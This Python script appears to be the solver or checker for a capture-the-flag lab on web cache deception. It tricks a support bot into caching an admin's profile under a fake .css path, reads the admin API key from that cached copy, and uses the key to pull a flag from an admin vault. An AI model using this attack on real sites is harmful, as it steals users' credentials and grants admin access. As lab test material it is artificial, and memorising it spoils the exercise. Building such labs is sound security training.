import json
import os
import random
import urllib.request


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "cache-deception.labs.localhost")
    capture_path = f"/api/account/me/audit-glitch-{random.randint(1000, 99999)}.css"

    report_req = urllib.request.Request(
        f"{proxy_url}/support/report",
        data=json.dumps({"path": capture_path}).encode("utf-8"),
        headers={"Host": lab_host, "Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(report_req, timeout=8) as r:
        assert r.status == 200

    cached_req = urllib.request.Request(f"{proxy_url}{capture_path}", headers={"Host": lab_host})
    with urllib.request.urlopen(cached_req, timeout=5) as c:
        assert c.headers.get("X-Cache") == "HIT"
        ops_profile = json.loads(c.read().decode("utf-8"))
        assert ops_profile.get("role") == "ops_admin"
        api_key = ops_profile["apiKey"]

    vault_req = urllib.request.Request(
        f"{proxy_url}/api/admin/audit-vault",
        headers={"Host": lab_host, "X-Admin-Key": api_key},
    )
    with urllib.request.urlopen(vault_req, timeout=5) as v:
        vault = json.loads(v.read().decode("utf-8"))
        assert "EH{" in vault["flag"]


if __name__ == "__main__":
    verify()
